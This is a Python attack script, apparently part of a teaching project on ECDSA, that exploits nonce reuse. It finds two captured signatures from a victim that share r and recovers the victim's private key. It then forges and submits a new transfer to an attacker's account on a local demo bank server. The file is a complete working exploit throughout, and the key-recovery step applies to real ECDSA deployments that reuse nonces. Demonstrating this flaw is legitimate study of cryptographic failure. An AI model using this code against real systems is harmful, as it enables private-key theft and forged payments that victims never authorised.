"""
THE headline attack of this project.

If two different messages are signed with the SAME ECDSA nonce k,
their signatures share the same r (since r = (k*G).x mod n depends
only on k). Given:
    s1 = k^-1 (h1 + r*d)   mod n
    s2 = k^-1 (h2 + r*d)   mod n
subtracting gives:
    s1 - s2 = k^-1 (h1 - h2)   mod n
    k       = (h1 - h2) * (s1 - s2)^-1   mod n
and then the private key falls out of either equation:
    d = (s1*k - h1) * r^-1   mod n

This script plays the network attacker: it reads two captured
transactions (same sender, same r -> reused nonce), recovers the
victim's private key, and uses it to forge and submit an entirely
new, attacker-chosen transfer that the bank will accept as
genuinely signed by the victim.

Usage:
    python -m attacks.nonce_reuse traffic.jsonl --victim alice --attacker mallory --amount 900
"""

import argparse
import json
import sys
import time
from pathlib import Path

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from ecc.curve import N, mod_inverse
from ecc.ecdsa import sign
from bank import transaction

SERVER = "http://127.0.0.1:5000"


def _hash_like_sign(msg: bytes) -> int:
    from ecc.ecdsa import _hash_to_int
    return _hash_to_int(msg)


def recover_private_key(entry1, entry2):
    """entry1/entry2 are two captured wire payloads with the same r."""
    r1, s1 = int(entry1["r"], 16), int(entry1["s"], 16)
    r2, s2 = int(entry2["r"], 16), int(entry2["s"], 16)
    assert r1 == r2, "these two signatures do not share r -- not a nonce reuse"

    msg1 = transaction.encode(entry1["sender"], entry1["recipient"], entry1["amount"],
                               entry1["seq"], entry1["timestamp"])
    msg2 = transaction.encode(entry2["sender"], entry2["recipient"], entry2["amount"],
                               entry2["seq"], entry2["timestamp"])
    h1 = _hash_like_sign(msg1)
    h2 = _hash_like_sign(msg2)

    s_diff_inv = mod_inverse((s1 - s2) % N, N)
    k = ((h1 - h2) * s_diff_inv) % N
    d = ((s1 * k - h1) * mod_inverse(r1, N)) % N
    return d, k


def find_reused_pair(traffic_path, victim):
    seen = {}
    entries = [json.loads(l) for l in Path(traffic_path).read_text().splitlines() if l.strip()]
    for e in entries:
        if e["sender"] != victim:
            continue
        r = e["r"]
        if r in seen:
            return seen[r], e
        seen[r] = e
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("traffic_file")
    ap.add_argument("--victim", required=True)
    ap.add_argument("--attacker", required=True)
    ap.add_argument("--amount", required=True)
    args = ap.parse_args()

    pair = find_reused_pair(args.traffic_file, args.victim)
    if not pair:
        print("No reused-nonce pair found in the captured traffic for that sender.")
        return
    e1, e2 = pair
    print(f"[*] Found two signatures from '{args.victim}' sharing r = {e1['r']}")

    d, k = recover_private_key(e1, e2)
    print(f"[+] Recovered private key d = {hex(d)}")
    print(f"[+] Recovered nonce      k = {hex(k)}")

    # Forge a brand-new transaction, never seen or approved by the victim.
    accounts = requests.get(f"{SERVER}/accounts").json()
    seq = accounts[args.victim]["last_seq"] + 1
    timestamp = str(time.time())
    msg = transaction.encode(args.victim, args.attacker, args.amount, seq, timestamp)
    # Sign with the stolen key. Using a fresh secure nonce here so the
    # forged signature doesn't itself trip the (already-fixed) reuse bug.
    r, s = sign(msg, d, nonce_mode="csprng")

    payload = {"sender": args.victim, "recipient": args.attacker, "amount": args.amount,
               "seq": seq, "timestamp": timestamp, "r": hex(r), "s": hex(s)}
    resp = requests.post(f"{SERVER}/transfer", json=payload)
    print("[*] Forged transfer submitted to the bank:")
    print(json.dumps(resp.json(), indent=2))


if __name__ == "__main__":
    main()
